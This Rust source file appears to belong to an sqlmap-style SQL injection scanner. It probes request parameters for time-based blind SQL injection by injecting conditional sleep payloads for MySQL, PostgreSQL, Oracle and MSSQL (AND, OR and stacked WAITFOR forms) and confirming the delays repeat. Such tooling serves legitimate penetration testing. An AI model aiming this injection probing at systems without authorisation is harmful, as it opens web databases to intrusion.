//! Time-based blind detection: inject a conditional delay and confirm the
//! response time tracks it. A reproducible delay is a strong, content-agnostic
//! signal, and which payload shape worked also fingerprints the backend —
//! MySQL's own richer `SLEEP`-based probe set, or each other back-end's own
//! conditional sleep (inline for PostgreSQL/Oracle, a stacked `WAITFOR` for
//! MSSQL via [`Dialect::stacked_cond_sleep`]; SQLite has no sleep primitive
//! at all, so it is not tried here).

use crate::detect::{Baseline, DetectCtx};
use crate::model::{InjectionPoint, Parameter};
use anyhow::Result;
use rsmap_payloads::{default_boundaries, dialect::Dialect, mysql, Boundary, Dbms, Technique};

/// Fraction of the requested delay the response must exceed to count as a hit.
const DELAY_FACTOR: f64 = 0.9;

/// Back-ends with their own conditional sleep, beyond MySQL's richer,
/// separately-tried payload set.
const OTHER_CANDIDATES: &[Dbms] = &[Dbms::PostgreSql, Dbms::MsSql, Dbms::Oracle];

pub async fn probe(
    ctx: &DetectCtx,
    param: &Parameter,
    baseline: &Baseline,
) -> Result<Option<InjectionPoint>> {
    let secs = ctx.time_sec.max(1);
    let threshold = secs as f64 * DELAY_FACTOR;
    let baseline_rtt = baseline.response.elapsed.as_secs_f64();

    // If the site is already slower than our threshold, time-based is unsafe.
    if baseline_rtt >= threshold {
        return Ok(None);
    }

    for boundary in default_boundaries() {
        // MySQL: richer payload set (SLEEP, nested subquery, stacked).
        for payload in mysql::time_delay_payloads(secs) {
            // `OR SLEEP(...)` can delay on every row; gate behind --risk >= 2.
            let risky = payload.contains("OR SLEEP");
            if let Some(ip) = confirm(
                ctx,
                param,
                boundary,
                &payload,
                threshold,
                baseline_rtt,
                risky,
                Dbms::MySql,
            )
            .await?
            {
                return Ok(Some(ip));
            }
        }

        // Every other back-end with its own conditional sleep.
        for &candidate in OTHER_CANDIDATES {
            let dialect = Dialect::for_dbms(candidate);
            for (payload, risky) in time_probes(&dialect, secs) {
                if let Some(ip) = confirm(
                    ctx,
                    param,
                    boundary,
                    &payload,
                    threshold,
                    baseline_rtt,
                    risky,
                    candidate,
                )
                .await?
                {
                    return Ok(Some(ip));
                }
            }
        }
    }
    Ok(None)
}

/// `(payload, is_risky)` pairs for one back-end: an `AND`-gated delay plus,
/// where the back-end has no stacked form, an `OR`-gated variant (gated
/// behind `--risk >= 2`, as it can delay on every row).
fn time_probes(dialect: &Dialect, secs: u32) -> Vec<(String, bool)> {
    match dialect.stacked_cond_sleep("1=1", secs) {
        Some(stacked) => vec![(format!(";{stacked}"), false)],
        None => {
            let sleeper = dialect.cond_sleep("1=1", secs);
            vec![
                (format!(" AND {sleeper}"), false),
                (format!(" OR {sleeper}"), true),
            ]
        }
    }
}

/// Inject `payload` and confirm it reproducibly delays past `threshold`.
#[allow(clippy::too_many_arguments)]
async fn confirm(
    ctx: &DetectCtx,
    param: &Parameter,
    boundary: &'static Boundary,
    payload: &str,
    threshold: f64,
    baseline_rtt: f64,
    risky: bool,
    dbms: Dbms,
) -> Result<Option<InjectionPoint>> {
    if risky && ctx.risk < 2 {
        return Ok(None);
    }
    let value = ctx.inject(param, boundary, payload);
    let first = ctx.request(param, &value).await?;
    if first.elapsed.as_secs_f64() < threshold {
        return Ok(None);
    }
    // Confirm it is reproducible and not a one-off network blip.
    let second = ctx.request(param, &value).await?;
    if second.elapsed.as_secs_f64() < threshold {
        return Ok(None);
    }
    Ok(Some(InjectionPoint {
        place: param.place,
        parameter: param.name.clone(),
        technique: Technique::TimeBlind,
        dbms: Some(dbms),
        payload: format!("{}{}{}", boundary.prefix, payload, boundary.suffix),
        boundary: boundary.label.to_string(),
        confidence: 0.9,
        note: format!(
            "response delayed ~{:.1}s for a {}s payload (baseline ~{:.2}s)",
            second.elapsed.as_secs_f64(),
            ctx.time_sec,
            baseline_rtt
        ),
    }))
}
